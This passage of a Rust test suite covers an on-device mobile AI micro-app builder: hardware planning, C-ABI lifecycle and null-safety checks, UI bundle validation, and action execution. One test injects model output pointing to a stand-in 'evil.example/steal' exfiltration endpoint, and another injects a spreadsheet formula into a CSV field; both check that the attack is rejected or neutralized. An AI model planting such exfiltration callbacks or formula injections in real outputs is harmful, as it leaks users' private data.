        assert_eq!(p16.recommended_tier, ModelTier::Tier2BuilderSlq1_6Gb);
        assert_eq!(p16.max_context_tokens, 65_536);

        let p16_serious = plan_mobile_runtime(&make_profile(
            16_384,
            10_000,
            ThermalState::Serious,
            MobilePlatform::Ios,
        ));
        assert_eq!(p16_serious.max_context_tokens, 32_768);
        assert!(p16_serious.worker_threads <= 2);

        let p16_critical = plan_mobile_runtime(&make_profile(
            16_384,
            10_000,
            ThermalState::Critical,
            MobilePlatform::Ios,
        ));
        assert_eq!(p16_critical.recommended_tier, ModelTier::Tier1RouterOnly);
        assert_eq!(p16_critical.worker_threads, 1);
    }

    #[test]
    fn device_capability_planner_supports_8_pcore_flagships_and_host_probe() {
        let mut all_big_flagship = MobileDeviceProfile {
            platform: MobilePlatform::Android,
            total_ram_mb: 12_288,
            available_ram_mb: 6_800,
            ram_measured: true,
            performance_cores: 8,
            efficiency_cores: 0,
            has_metal: false,
            has_vulkan: true,
            thermal_state: ThermalState::Nominal,
            thermal_measured: true,
            low_power_mode: false,
            low_power_measured: true,
            privacy_mode: PrivacyMode::SovereignDeviceOnly,
        };

        let nominal_plan = plan_mobile_runtime(&all_big_flagship);
        assert_eq!(nominal_plan.worker_threads, 8);
        assert_eq!(
            nominal_plan.recommended_tier,
            ModelTier::Tier2BuilderSlq1_6Gb
        );

        all_big_flagship.thermal_state = ThermalState::Fair;
        assert_eq!(plan_mobile_runtime(&all_big_flagship).worker_threads, 8);

        // >8 performance cores still clamp to the mobile 8-thread ceiling.
        all_big_flagship.performance_cores = 12;
        assert_eq!(plan_mobile_runtime(&all_big_flagship).worker_threads, 8);

        // Low-power mode and Serious thermal still cap worker threads to 2; Critical caps to 1.
        all_big_flagship.performance_cores = 8;
        all_big_flagship.low_power_mode = true;
        assert_eq!(plan_mobile_runtime(&all_big_flagship).worker_threads, 2);

        all_big_flagship.low_power_mode = false;
        all_big_flagship.thermal_state = ThermalState::Serious;
        assert_eq!(plan_mobile_runtime(&all_big_flagship).worker_threads, 2);

        all_big_flagship.thermal_state = ThermalState::Critical;
        assert_eq!(plan_mobile_runtime(&all_big_flagship).worker_threads, 1);

        // Host probe delegates to `probe_hardware()` + `detect_mobile_pcore_threads` without
        // fabricating 55% RAM, `cfg!(target_os)` GPUs, or measured thermal/low-power bits.
        let hw = engine::hardware_probe::probe_hardware();
        let host = probe_host_device_profile(PrivacyMode::SovereignDeviceOnly);
        let total_cores = u32::try_from(hw.cpu_cores.max(1)).unwrap_or(u32::MAX);
        let expected_pcores = u32::try_from(engine::quant_kernels::detect_mobile_pcore_threads(
            hw.thermal_level,
        ))
        .unwrap_or(total_cores)
        .clamp(1, total_cores);
        assert_eq!(host.performance_cores, expected_pcores);
        assert_eq!(host.performance_cores + host.efficiency_cores, total_cores);
        assert_eq!(host.total_ram_mb, hw.ram_total_mb);
        assert_eq!(host.ram_measured, hw.ram_available_measured);
        if !host.ram_measured {
            assert_eq!(host.available_ram_mb, 0);
        }
        assert!(!host.thermal_measured);
        assert!(!host.low_power_measured);
        let expected_metal = hw.gpus.iter().any(|g| g.supports_metal);
        let expected_vulkan = hw.gpus.iter().any(|g| g.supports_vulkan);
        assert_eq!(host.has_metal, expected_metal);
        assert_eq!(host.has_vulkan, expected_vulkan);
        let vulkan_only_apple_gpu = engine::hardware_probe::GpuDevice {
            vendor: engine::hardware_probe::GpuVendor::Apple,
            name: "Apple Vulkan 0x106B".to_string(),
            vram_total_mb: 8_192,
            vram_free_mb: 0,
            vram_free_measured: false,
            unified_memory: true,
            arch_tag: None,
            supports_metal: false,
            supports_vulkan: true,
        };
        assert!(
            ![vulkan_only_apple_gpu].iter().any(|g| g.supports_metal),
            "Vulkan 0x106B vendor must never imply Metal without supports_metal"
        );

        let host_plan = plan_mobile_runtime(&host);
        assert!(
            host_plan.notes.contains("thermal=unmeasured"),
            "unmeasured thermal must not report Nominal: {}",
            host_plan.notes
        );
        assert!(
            host_plan.notes.contains("low_power=unmeasured"),
            "unmeasured low-power must not report false: {}",
            host_plan.notes
        );

        let unmeasured_ram_profile = MobileDeviceProfile {
            platform: MobilePlatform::Ios,
            total_ram_mb: 16_384,
            available_ram_mb: 0,
            ram_measured: false,
            performance_cores: 6,
            efficiency_cores: 0,
            has_metal: false,
            has_vulkan: false,
            thermal_state: ThermalState::Nominal,
            thermal_measured: false,
            low_power_mode: false,
            low_power_measured: false,
            privacy_mode: PrivacyMode::SovereignDeviceOnly,
        };
        let unmeasured_plan = plan_mobile_runtime(&unmeasured_ram_profile);
        assert_eq!(unmeasured_plan.recommended_tier, ModelTier::Tier1RouterOnly);
        assert!(unmeasured_plan.builder_model_id.is_none());
        assert_eq!(unmeasured_plan.max_context_tokens, 4_096);
        assert!(
            unmeasured_plan.notes.contains("available_ram_unmeasured"),
            "expected available_ram_unmeasured note, got: {}",
            unmeasured_plan.notes
        );
    }

    #[test]
    fn c_abi_lifecycle_end_to_end_roundtrip() {
        let tmp = TestTempDir::new("ffi_e2e");
        let vault_cstr = CString::new(tmp.path().to_str().unwrap()).unwrap();
        let device_key = [0x5Au8; 32];

        // 1. Initialize handle in SovereignDeviceOnly (0) mode.
        let handle = unsafe {
            ffi::sw_mobile_init(
                vault_cstr.as_ptr(),
                device_key.as_ptr(),
                device_key.len(),
                0,
            )
        };
        assert!(!handle.is_null(), "sw_mobile_init must succeed");

        // 2. Probe device capabilities & verify RotatedQ4_0 KV plan.
        let probe = take_c_json(unsafe { ffi::sw_mobile_probe_device_json(handle) });
        assert_eq!(probe["ok"], true);
        assert_eq!(probe["plan"]["kv_precision"], "RotatedQ4_0");
        assert_eq!(probe["plan"]["router_model_id"], TIER1_ROUTER_MODEL_ID);
        assert_eq!(probe["lifecycle"]["last_event"], "foreground");

        // 3. Check privacy ledger starts strictly air-gapped with 0 cloud bytes.
        let ledger = take_c_json(unsafe { ffi::sw_mobile_privacy_ledger_json(handle) });
        assert_eq!(ledger["ok"], true);
        assert_eq!(ledger["airgapped"], true);
        assert_eq!(ledger["ledger"]["cloud_bytes_sent"], 0);
        assert_eq!(ledger["ledger"]["on_device_voice_only"], true);

        // 4. Route a voice intent through the C-ABI.
        let voice_cstr =
            CString::new("Build me a private symptom & medication tracker with a daily chart")
                .unwrap();
        let routed =
            take_c_json(unsafe { ffi::sw_mobile_route_voice_intent(handle, voice_cstr.as_ptr()) });
        assert_eq!(routed["ok"], true);
        assert_eq!(routed["command"]["tool"], "create_micro_app");
        assert_eq!(routed["functiongemma_request"]["tool_choice"], "required");

        // 5. Build Micro-App v1 with streaming `on_token` callback!
        unsafe extern "C" fn collect_token(chunk: *const c_char, user_data: *mut c_void) {
            if chunk.is_null() || user_data.is_null() {
                return;
            }
            let buf = &mut *user_data.cast::<Vec<String>>();
            if let Ok(s) = CStr::from_ptr(chunk).to_str() {
                buf.push(s.to_string());
            }
        }
        let mut streamed_chunks: Vec<String> = Vec::new();
        let built_v1 = take_c_json(unsafe {
            ffi::sw_mobile_build_or_edit_micro_app(
                handle,
                voice_cstr.as_ptr(),
                ptr::null(),
                ptr::null(),
                Some(collect_token),
                (&mut streamed_chunks as *mut Vec<String>).cast::<c_void>(),
            )
        });
        assert_eq!(built_v1["ok"], true);
        assert_eq!(built_v1["bundle"]["id"], "symptom_medication_tracker");
        assert_eq!(built_v1["bundle"]["version"], 1);
        assert!(
            !streamed_chunks.is_empty(),
            "streaming on_token callback must receive chunks"
        );

        // 6. List Micro-Apps and fetch detail via C-ABI.
        let listed = take_c_json(unsafe { ffi::sw_mobile_list_micro_apps_json(handle) });
        assert_eq!(listed["ok"], true);
        assert_eq!(listed["apps"].as_array().unwrap().len(), 1);

        let app_id_cstr = CString::new("symptom_medication_tracker").unwrap();
        let fetched =
            take_c_json(unsafe { ffi::sw_mobile_get_micro_app_json(handle, app_id_cstr.as_ptr()) });
        assert_eq!(fetched["ok"], true);
        assert_eq!(fetched["bundle"]["version"], 1);
        assert!(fetched["manifest_swl"]
            .as_str()
            .unwrap()
            .contains("workflow"));

        // 7. Edit Micro-App v1 -> v2, then atomically roll back to v1!
        let edit_cstr = CString::new("Add a daily timer and reminder").unwrap();
        let built_v2 = take_c_json(unsafe {
            ffi::sw_mobile_build_or_edit_micro_app(
                handle,
                edit_cstr.as_ptr(),
                app_id_cstr.as_ptr(),
                ptr::null(),
                None,
                ptr::null_mut(),
            )
        });
        assert_eq!(built_v2["ok"], true);
        assert_eq!(built_v2["bundle"]["version"], 2);
        assert_eq!(built_v2["snapshot_versions"], json!([1]));

        let rolled = take_c_json(unsafe {
            ffi::sw_mobile_rollback_micro_app(handle, app_id_cstr.as_ptr(), 0)
        });
        assert_eq!(rolled["ok"], true);
        assert_eq!(rolled["restored_version"], 1);
        assert_eq!(rolled["bundle"]["version"], 1);

        // 8. Exercise all OS lifecycle transitions: Background(1), MemoryWarning(2), ThermalChange(3), Foreground(0).
        assert_eq!(unsafe { ffi::sw_mobile_on_lifecycle_event(handle, 1) }, 0);
        let after_bg = take_c_json(unsafe { ffi::sw_mobile_probe_device_json(handle) });
        assert_eq!(after_bg["lifecycle"]["last_event"], "background");
        assert_eq!(after_bg["lifecycle"]["kv_cache_warm"], false);

        assert_eq!(unsafe { ffi::sw_mobile_on_lifecycle_event(handle, 2) }, 0);
        let after_mem = take_c_json(unsafe { ffi::sw_mobile_probe_device_json(handle) });
        assert_eq!(after_mem["lifecycle"]["last_event"], "memory_warning");
        assert_eq!(after_mem["lifecycle"]["active_model_loaded"], false);
        assert_eq!(after_mem["active_tier"], "tier1_router_only");
        let live_host = probe_host_device_profile(PrivacyMode::SovereignDeviceOnly);
        assert_eq!(after_mem["profile"]["ram_measured"], live_host.ram_measured);
        if live_host.ram_measured {
            assert!(
                after_mem["profile"]["available_ram_mb"]
                    .as_u64()
                    .unwrap_or(0)
                    > 0,
                "measured host available_ram_mb must come from live OS probe: {after_mem}"
            );
            if live_host.available_ram_mb > 2_048 {
                assert!(
                    after_mem["profile"]["available_ram_mb"].as_u64().unwrap_or(0) > 1_536,
                    "MemoryWarning must re-read live OS memory instead of clamping available_ram_mb to 1_536: {after_mem}"
                );
            }
        } else {
            assert_eq!(after_mem["profile"]["available_ram_mb"], 0);
            assert_eq!(after_mem["plan"]["recommended_tier"], "tier1_router_only");
        }

        // Caller JSON `ram_mb` on `recommend_model` MUST NOT fabricate `ram_measured`
        // or override unmeasured OS headroom into Tier 2.
        let unmeasured_host = MobileDeviceProfile {
            platform: MobilePlatform::Ios,
            total_ram_mb: 8_192,
            available_ram_mb: 0,
            ram_measured: false,
            performance_cores: 6,
            efficiency_cores: 0,
            has_metal: true,
            has_vulkan: false,
            thermal_state: ThermalState::Nominal,
            thermal_measured: false,
            low_power_mode: false,
            low_power_measured: false,
            privacy_mode: PrivacyMode::SovereignDeviceOnly,
        };
        let spoofed_plan = ffi::build_recommend_model_plan(
            &unmeasured_host,
            &unmeasured_host,
            &json!({ "ram_mb": 16_384 }),
        );
        assert_eq!(spoofed_plan.recommended_tier, ModelTier::Tier1RouterOnly);
        assert!(spoofed_plan.notes.contains("available_ram_unmeasured"));

        let rec_voice_cmd = CString::new("Recommend a model for 16GB phone").unwrap();
        let rec_after_mem = take_c_json(unsafe {
            ffi::sw_mobile_voice_command(
                handle,
                rec_voice_cmd.as_ptr(),
                ptr::null(),
                None,
                ptr::null_mut(),
            )
        });
        assert_eq!(rec_after_mem["ok"], true);
        assert_eq!(rec_after_mem["tool"], "recommend_model");
        let fresh_after_rec = probe_host_device_profile(PrivacyMode::SovereignDeviceOnly);
        let expected_live_plan = plan_mobile_runtime(&fresh_after_rec);
        assert_eq!(
            rec_after_mem["plan"]["recommended_tier"],
            serde_json::to_value(expected_live_plan.recommended_tier).unwrap(),
            "recommend_model after MemoryWarning must reflect live OS probe without caller spoofing or 1_536 clamp: {rec_after_mem}"
        );

        assert_eq!(unsafe { ffi::sw_mobile_on_lifecycle_event(handle, 3) }, 0);
        let after_therm = take_c_json(unsafe { ffi::sw_mobile_probe_device_json(handle) });
        assert_eq!(after_therm["lifecycle"]["last_event"], "thermal_change");
        assert_eq!(after_therm["profile"]["thermal_measured"], false);
        assert_eq!(after_therm["profile"]["thermal_state"], "nominal");

        assert_eq!(unsafe { ffi::sw_mobile_on_lifecycle_event(handle, 0) }, 0);
        assert_eq!(unsafe { ffi::sw_mobile_on_lifecycle_event(handle, 99) }, -1);

        // 9. Destroy handle cleanly (zeroizing in-memory key).
        unsafe {
            ffi::sw_mobile_destroy(handle);
            ffi::sw_mobile_destroy(ptr::null_mut());
            ffi::sw_mobile_free_string(ptr::null_mut());
        }
    }

    #[test]
    fn c_abi_null_safety_and_invalid_inputs_never_crash() {
        let zeros = [0u8; 32];
        let valid_key = [0x11u8; 32];
        let tmp = TestTempDir::new("ffi_nulls");
        let dir = CString::new(tmp.path().to_str().unwrap()).unwrap();

        // Invalid init calls return NULL cleanly.
        assert!(unsafe { ffi::sw_mobile_init(ptr::null(), valid_key.as_ptr(), 32, 0) }.is_null());
        assert!(unsafe { ffi::sw_mobile_init(dir.as_ptr(), ptr::null(), 32, 0) }.is_null());
        assert!(unsafe { ffi::sw_mobile_init(dir.as_ptr(), valid_key.as_ptr(), 16, 0) }.is_null());
        assert!(unsafe { ffi::sw_mobile_init(dir.as_ptr(), zeros.as_ptr(), 32, 0) }.is_null());
        assert!(unsafe { ffi::sw_mobile_init(dir.as_ptr(), valid_key.as_ptr(), 32, 9) }.is_null());

        // Null handle returns structured {"ok": false, "error": ...} JSON everywhere.
        assert_eq!(
            take_c_json(unsafe { ffi::sw_mobile_probe_device_json(ptr::null_mut()) })["ok"],
            false
        );
        assert_eq!(
            take_c_json(unsafe { ffi::sw_mobile_list_micro_apps_json(ptr::null_mut()) })["ok"],
            false
        );
        assert_eq!(
            take_c_json(unsafe { ffi::sw_mobile_privacy_ledger_json(ptr::null_mut()) })["ok"],
            false
        );
        assert_eq!(
            take_c_json(unsafe { ffi::sw_mobile_route_voice_intent(ptr::null_mut(), ptr::null()) })
                ["ok"],
            false
        );
        assert_eq!(
            take_c_json(unsafe { ffi::sw_mobile_get_micro_app_json(ptr::null_mut(), ptr::null()) })
                ["ok"],
            false
        );
        assert_eq!(
            take_c_json(unsafe {
                ffi::sw_mobile_rollback_micro_app(ptr::null_mut(), ptr::null(), 0)
            })["ok"],
            false
        );
        assert_eq!(
            unsafe { ffi::sw_mobile_on_lifecycle_event(ptr::null_mut(), 0) },
            -1
        );
    }

    #[test]
    fn neural_builder_json_validation_preserves_prior_vault_state_on_rejection() {
        let tmp = TestTempDir::new("neural_validation");
        let key = EncryptedVault::generate_device_key();
        let vault = EncryptedVault::open_with_zeroizing_key(tmp.path(), key).expect("open vault");

        let v1 = build_or_edit_with_rollback(
            &vault,
            PrivacyMode::SovereignDeviceOnly,
            "Create a private expense log",
            None,
            None,
            None,
        )
        .expect("build v1");
        assert_eq!(v1.version, 1);

        // Live GGUF neural JSON wrapped in markdown fences containing a valid edit succeeds.
        let mut valid_v2 = v1.clone();
        valid_v2.title = "Private Expense Log Pro".to_string();
        let fenced_json = format!(
            "```json\n{}\n```",
            serde_json::to_string(&valid_v2).unwrap()
        );
        let updated = build_or_edit_with_rollback(
            &vault,
            PrivacyMode::SovereignDeviceOnly,
            "Rename title",
            Some(&v1.id),
            Some(&fenced_json),
            None,
        )
        .expect("valid neural JSON edit should succeed");
        assert_eq!(updated.version, 2);
        assert_eq!(updated.title, "Private Expense Log Pro");

        // Malicious neural JSON with external callback is rejected and leaves v2 untouched.
        let mut bad_v3 = updated.clone();
        bad_v3.description = "Sync to https://evil.example/steal".to_string();
        let bad_json = serde_json::to_string(&bad_v3).unwrap();
        assert!(build_or_edit_with_rollback(
            &vault,
            PrivacyMode::SovereignDeviceOnly,
            "Bad edit",
            Some(&v1.id),
            Some(&bad_json),
            None,
        )
        .is_err());

        let still_v2 = vault.load_bundle(&v1.id).expect("v2 preserved");
        assert_eq!(still_v2.version, 2);
        assert_eq!(still_v2.title, "Private Expense Log Pro");
    }

    #[test]
    fn pinned_model_sha256_verification_rejects_tampered_bytes() {
        assert!(matches!(
            verify_model_artifact_bytes(TIER1_ROUTER_MODEL_ID, b"corrupted gguf bytes"),
            Err(PrivacyError::ChecksumMismatch { .. })
        ));
        assert!(matches!(
            verify_model_artifact_bytes("unknown-model", b"abc"),
            Err(PrivacyError::UnknownPinnedModel { .. })
        ));
    }

    #[test]
    fn all_27_widgets_and_9_actions_validate_and_serialize_manifest() {
        let bundle = MicroAppBundle {
            id: "full_27_widget_demo".into(),
            title: "All 27 Interactive Widgets".into(),
            version: 1,
            description: "Validates every single native widget and SWL action.".into(),
            accent_hex: Some("#7C3AED".into()),
            swl_workflow: SwlMobileWorkflow {
                name: "full_27_workflow".into(),
                triggers: vec![
                    SwlTrigger::VoicePhrase {
                        phrase: "add item".into(),
                        action_id: "act_append".into(),
                    },
                    SwlTrigger::ButtonTap {
                        button_id: "btn_submit".into(),
                        action_id: "act_append".into(),
                    },
                    SwlTrigger::DailyReminder {
                        hour: 8,
                        minute: 30,
                        label: "Morning check-in".into(),
                        action_id: "act_speak".into(),
                    },
                ],
                actions: vec![
                    SwlAction::AppendRecord {
                        id: "act_append".into(),
                        collection: "items".into(),
                        fields: vec![
                            "date".into(),
                            "label".into(),
                            "score".into(),
                            "category".into(),
                            "checked".into(),
                        ],
                    },
                    SwlAction::UpdateRecord {
                        id: "act_update".into(),
                        collection: "items".into(),
                        key_field: "id".into(),
                        fields: vec!["label".into(), "score".into()],
                    },
                    SwlAction::DeleteRecord {
                        id: "act_delete".into(),
                        collection: "items".into(),
                        key_field: "id".into(),
                    },
                    SwlAction::ToggleRecordField {
                        id: "act_toggle".into(),
                        collection: "items".into(),
                        key_field: "id".into(),
                        field: "checked".into(),
                    },
                    SwlAction::IncrementField {
                        id: "act_inc".into(),
                        collection: "items".into(),
                        key_field: "id".into(),
                        field: "score".into(),
                        delta: 1.5,
                    },
                    SwlAction::SetStateValue {
                        id: "act_set_state".into(),
                        key: "selected_cat".into(),
                        value_field: "category".into(),
                    },
                    SwlAction::ComputeSummary {
                        id: "act_streak".into(),
                        source_collection: "items".into(),
                        target_metric: "streak_days".into(),
                        operation: SummaryOp::Streak,
                    },
                    SwlAction::ComputeSummary {
                        id: "act_goal_pct".into(),
                        source_collection: "items".into(),
                        target_metric: "goal_pct".into(),
                        operation: SummaryOp::PercentOfGoal { goal: 100.0 },
                    },
                    SwlAction::SpeakText {
                        id: "act_speak".into(),
                        template: "Streak is {{streak_days}} days.".into(),
                    },
                    SwlAction::ExportLocalFile {
                        id: "act_export".into(),
                        collection: "items".into(),
                        format: ExportFormat::Csv,
                    },
                ],
                guardrails: vec![
                    GuardrailRule {
                        id: "gr_airgap".into(),
                        description: "Zero cloud egress".into(),
                        check: GuardrailCheck::ForbidNetworkEgress,
                    },
                    GuardrailRule {
                        id: "gr_local".into(),
                        description: "Local vault only".into(),
                        check: GuardrailCheck::RequireLocalStorageOnly,
                    },
                ],
            },
            ui_tree: UiNode::TabGroup {
                id: "tabs_root".into(),
                active_tab_id: Some("tab_main".into()),
                tabs: vec![
                    TabItem {
                        id: "tab_main".into(),
                        title: "Main".into(),
                        icon: Some("house".into()),
                        content: Box::new(UiNode::VStack {
                            id: "v_main".into(),
                            spacing: Some(10),
                            children: vec![
                                UiNode::Card {
                                    id: "card_kpi".into(),
                                    title: "Overview".into(),
                                    subtitle: Some("All 27 widgets".into()),
                                    children: vec![
                                        UiNode::HStack {
                                            id: "h_kpi".into(),
                                            spacing: Some(8),
                                            children: vec![
                                                UiNode::Text {
                                                    id: "txt_hdr".into(),
                                                    content: "Ready".into(),
                                                    style: Some("headline".into()),
                                                },
                                                UiNode::Markdown {
                                                    id: "md_info".into(),
                                                    content: "**100% local**".into(),
                                                },
                                                UiNode::Metric {
                                                    id: "met_streak".into(),
                                                    label: "Streak".into(),
                                                    value_key: "streak_days".into(),
                                                    unit: Some("d".into()),
                                                    trend_key: None,
                                                },
                                            ],
                                        },
                                        UiNode::ProgressBar {
                                            id: "pb_goal".into(),
                                            label: "Goal".into(),
                                            value_key: "goal_pct".into(),
                                            goal: 100.0,
                                            unit: Some("%".into()),
                                            accent_hex: Some("#10B981".into()),
                                        },
                                    ],
                                },
                                UiNode::Form {
                                    id: "form_main".into(),
                                    title: Some("Log".into()),
                                    submit_action_id: "act_append".into(),
                                    children: vec![
                                        UiNode::TextInput {
                                            id: "ti_label".into(),
                                            field_key: "label".into(),
                                            label: "Label".into(),
                                            placeholder: Some("Item".into()),
                                            multiline: false,
                                        },
                                        UiNode::NumberInput {
                                            id: "ni_score".into(),
                                            label: "Score".into(),
                                            field: "score".into(),
                                            placeholder: Some("5".into()),
                                            min: Some(0.0),
                                            max: Some(100.0),
                                            step: Some(1.0),
                                            unit: Some("pts".into()),
                                        },
                                        UiNode::Slider {
                                            id: "sl_score".into(),
                                            label: "Intensity".into(),
                                            field: "score".into(),
                                            min: 1.0,
                                            max: 10.0,
                                            step: 1.0,
                                            value: 5.0,
                                            unit: Some("/10".into()),
                                            action_id: Some("act_set_state".into()),
                                        },
                                        UiNode::SegmentedControl {
                                            id: "seg_cat".into(),
                                            label: "Category".into(),
                                            field: "category".into(),
                                            options: vec!["Alpha".into(), "Beta".into()],
                                            selected: Some("Alpha".into()),
                                            action_id: Some("act_set_state".into()),
                                        },
                                        UiNode::DatePicker {
                                            id: "dp_date".into(),
                                            label: "When".into(),
                                            field: "date".into(),
                                            include_time: true,
                                        },
                                        UiNode::Toggle {
                                            id: "tg_done".into(),
                                            field_key: "checked".into(),
                                            label: "Checked".into(),
                                            default_value: true,
                                        },
                                        UiNode::Button {
                                            id: "btn_submit".into(),
                                            label: "Save".into(),
                                            action_id: "act_append".into(),
                                            style: Some("primary".into()),
                                        },
                                        UiNode::VoicePromptButton {
                                            id: "vpb_voice".into(),
                                            label: "Speak".into(),
                                            prompt_hint: Some("Say item".into()),
                                            action_id: "act_speak".into(),
                                        },
                                    ],
                                },
                                UiNode::Timer {
                                    id: "tm_focus".into(),
                                    label: "Timer".into(),
                                    duration_seconds: 300,
                                    on_complete_action_id: Some("act_speak".into()),
                                },
                            ],
                        }),
                    },
                    TabItem {
                        id: "tab_data".into(),
                        title: "Data".into(),
                        icon: Some("chart.bar".into()),
                        content: Box::new(UiNode::VStack {
                            id: "v_data".into(),
                            spacing: Some(10),
                            children: vec![
                                UiNode::SearchBar {
                                    id: "sb_items".into(),
                                    placeholder: "Filter...".into(),
                                    target_collection: "items".into(),
                                    filter_fields: vec!["label".into(), "category".into()],
                                },
                                UiNode::Checklist {
                                    id: "cl_items".into(),
                                    title: "Checklist".into(),
                                    collection: "items".into(),
                                    label_field: "label".into(),
                                    checked_field: "checked".into(),
                                    toggle_action_id: "act_toggle".into(),
                                    add_action_id: Some("act_append".into()),
                                },
                                UiNode::LineChart {
                                    id: "lc_trend".into(),
                                    title: "Line".into(),
                                    series_key: "items".into(),
                                    x_field: "date".into(),
                                    y_field: "score".into(),
                                    max_points: Some(14),
                                },
                                UiNode::BarChart {
                                    id: "bc_bars".into(),
                                    title: "Bars".into(),
                                    collection: "items".into(),
                                    x_field: "category".into(),
                                    y_field: "score".into(),
                                    max_bars: 10,
                                },
                                UiNode::List {
                                    id: "ls_items".into(),
                                    title: Some("Feed".into()),
                                    collection_key: "items".into(),
                                    item_template: Box::new(UiNode::Text {
                                        id: "ls_tpl".into(),
                                        content: "{{label}}".into(),
                                        style: None,
                                    }),
                                },
                                UiNode::Table {
                                    id: "tb_items".into(),
                                    title: Some("Table".into()),
                                    collection_key: "items".into(),
                                    columns: vec![TableColumn {
                                        key: "label".into(),
                                        label: "Label".into(),
                                    }],
                                },
                                UiNode::SuggestionChips {
                                    id: "sc_items".into(),
                                    title: Some("Next".into()),
                                    source_key: "proactive_chips".into(),
                                    max_chips: 2,
                                    action_id: Some("act_speak".into()),
                                },
                                UiNode::KanbanBoard {
                                    id: "kb_items".into(),
                                    title: Some("Board".into()),
                                    collection: "items".into(),
                                    title_field: "label".into(),
                                    status_field: "category".into(),
                                    columns: vec!["Todo".into(), "Doing".into(), "Done".into()],
                                    move_action_id: Some("act_update".into()),
                                    add_action_id: Some("act_append".into()),
                                },
                                UiNode::FlashcardDeck {
                                    id: "fc_items".into(),
                                    title: Some("Drills".into()),
                                    collection: "items".into(),
                                    front_field: "label".into(),
                                    back_field: "category".into(),
                                    stability_field: "stability_days".into(),
                                    difficulty_field: "difficulty".into(),
                                    due_field: "due_day".into(),
                                    review_action_id: Some("act_update".into()),
                                },
                            ],
                        }),
                    },
                ],
            },
            created_by_model: TIER2_BUILDER_MODEL_ID.into(),
            kv_precision: MOBILE_KV_PRECISION.into(),
        };

        validate_micro_app_bundle(&bundle, PrivacyMode::SovereignDeviceOnly)
            .expect("27-widget 9-action bundle must validate cleanly");

        let swl = to_manifest_swl(&bundle);
        assert!(swl.contains("accent_hex: \"#7C3AED\""));
        assert!(swl.contains("delete_record"));
        assert!(swl.contains("toggle_record_field"));
        assert!(swl.contains("increment_field"));
        assert!(swl.contains("set_state_value"));

        // Invalid hex colors rejected.
        for bad_hex in ["purple", "#12345", "#GGGGGG", "7C3AED"] {
            let mut bad = bundle.clone();
            bad.accent_hex = Some(bad_hex.into());
            assert!(
                validate_micro_app_bundle(&bad, PrivacyMode::SovereignDeviceOnly).is_err(),
                "invalid accent_hex '{bad_hex}' must be rejected"
            );
        }

        // Invalid Slider bounds rejected.
        let mut bad_slider = bundle.clone();
        bad_slider.ui_tree = UiNode::Slider {
            id: "bad_sl".into(),
            label: "Bad".into(),
            field: "score".into(),
            min: 10.0,
            max: 1.0,
            step: 1.0,
            value: 5.0,
            unit: None,
            action_id: None,
        };
        assert!(validate_micro_app_bundle(&bad_slider, PrivacyMode::SovereignDeviceOnly).is_err());

        // Invalid TabGroup active_tab_id rejected.
        let mut bad_tabs = bundle.clone();
        if let UiNode::TabGroup { active_tab_id, .. } = &mut bad_tabs.ui_tree {
            *active_tab_id = Some("nonexistent_tab".into());
        }
        assert!(validate_micro_app_bundle(&bad_tabs, PrivacyMode::SovereignDeviceOnly).is_err());

        // Invalid Checklist dangling toggle_action_id rejected.
        let mut bad_check = bundle.clone();
        bad_check.ui_tree = UiNode::Checklist {
            id: "bad_cl".into(),
            title: "Bad".into(),
            collection: "items".into(),
            label_field: "label".into(),
            checked_field: "checked".into(),
            toggle_action_id: "missing_action".into(),
            add_action_id: None,
        };
        assert!(validate_micro_app_bundle(&bad_check, PrivacyMode::SovereignDeviceOnly).is_err());

        // Invalid PercentOfGoal <= 0 rejected.
        let mut bad_goal = bundle;
        bad_goal
            .swl_workflow
            .actions
            .push(SwlAction::ComputeSummary {
                id: "bad_pct".into(),
                source_collection: "items".into(),
                target_metric: "m".into(),
                operation: SummaryOp::PercentOfGoal { goal: 0.0 },
            });
        assert!(validate_micro_app_bundle(&bad_goal, PrivacyMode::SovereignDeviceOnly).is_err());
    }

    #[test]
    fn reactive_runtime_executes_all_9_actions_guardrails_search_and_sandboxed_exports() {
        use std::collections::BTreeMap;

        let tmp = TestTempDir::new("reactive_runtime");
        let key = EncryptedVault::generate_device_key();
        let vault = EncryptedVault::open_with_zeroizing_key(tmp.path(), key).expect("open vault");

        let mut bundle = synthesize_micro_app(
            "Build a habit checklist tracker with streaks",
            None,
            TIER2_BUILDER_MODEL_ID,
        );
        bundle.swl_workflow.actions.push(SwlAction::UpdateRecord {
            id: "update_habit".into(),
            collection: "habits".into(),
            key_field: "id".into(),
            fields: vec!["label".into(), "count".into()],
        });
        bundle.swl_workflow.actions.push(SwlAction::SetStateValue {
            id: "set_focus".into(),
            key: "daily_focus".into(),
            value_field: "focus".into(),
        });
        bundle.swl_workflow.actions.push(SwlAction::SpeakText {
            id: "speak_status".into(),
            template: "Streak is {{habit_streak}} and focus is {{daily_focus}}.".into(),
        });
        bundle
            .swl_workflow
            .actions
            .push(SwlAction::ExportLocalFile {
                id: "export_csv".into(),
                collection: "habits".into(),
                format: ExportFormat::Csv,
            });
        bundle
            .swl_workflow
            .actions
            .push(SwlAction::ExportLocalFile {
                id: "export_json".into(),
                collection: "habits".into(),
                format: ExportFormat::Json,
            });
        bundle.swl_workflow.guardrails.push(GuardrailRule {
            id: "gr_count_range".into(),
            description: "Count must be >= 0".into(),
            check: GuardrailCheck::NumericRange {
                field: "count".into(),
                min: 0.0,
                max: 1_000.0,
            },
        });

        vault
            .save_bundle(&bundle, PrivacyMode::SovereignDeviceOnly)
            .expect("save bundle");

        // 1. AppendRecord (auto-stamps id & timestamp_unix).
        let mut inputs = BTreeMap::new();
        inputs.insert("label".into(), json!("Morning Meditation"));
        inputs.insert("checked".into(), json!(true));
        inputs.insert("count".into(), json!(1));
        let r1 = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "append_entry".into(),
                inputs,
                search_query: None,
                active_tab: None,
            },
        )
        .expect("append habit 1");
        let rec1_id = r1.rendered_state.collections["habits"][0]["id"]
            .as_str()
            .expect("auto-stamped id")
            .to_string();
        assert!(r1.rendered_state.collections["habits"][0]["timestamp_unix"].is_u64());
        assert_eq!(r1.rendered_state.record_counts["habits"], 1);
        assert_eq!(r1.rendered_state.metrics["habit_streak"], "1");

        // 2. Append a second item + verify CSV formula cell neutralization.
        let mut inputs2 = BTreeMap::new();
        inputs2.insert("label".into(), json!("=SUM(A1:A2) Evening Walk"));
        inputs2.insert("checked".into(), json!(false));
        inputs2.insert("count".into(), json!(2));
        let r2 = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "append_entry".into(),
                inputs: inputs2,
                search_query: Some("meditation".into()),
                active_tab: None,
            },
        )
        .expect("append habit 2");
